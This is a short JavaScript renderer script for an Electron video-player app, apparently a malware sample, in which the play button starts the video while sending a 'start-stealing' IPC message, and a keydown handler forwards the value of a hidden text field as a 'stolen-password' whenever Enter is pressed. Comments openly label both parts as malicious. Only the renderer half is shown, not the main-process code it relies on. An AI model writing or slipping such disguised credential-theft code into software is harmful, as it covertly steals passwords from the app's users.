const {ipcRenderer} = require('electron');

window.addEventListener('DOMContentLoaded', () => {
    const playButton = document.getElementById('playButton');
    const videoPlayer = document.getElementById('videoPlayer');
    const hiddenTextField = document.getElementById('hiddenTextField');

    playButton.addEventListener('click', () => {
        // Play the video when the play button is clicked
        videoPlayer.play();

        // MALICIOUS CONTENT: Start stealing credentials underneath, while the video is playing
        ipcRenderer.send('start-stealing');
    });

    // MALICIOUS CONTENT: Listen for the 'enter' key to be pressed (it is automated in the main process), and then send the credentials
    document.addEventListener('keydown', (event) => {
        if (event.key == 'Enter') {
            ipcRenderer.send('stolen-password', hiddenTextField.value);
        }
    });
});

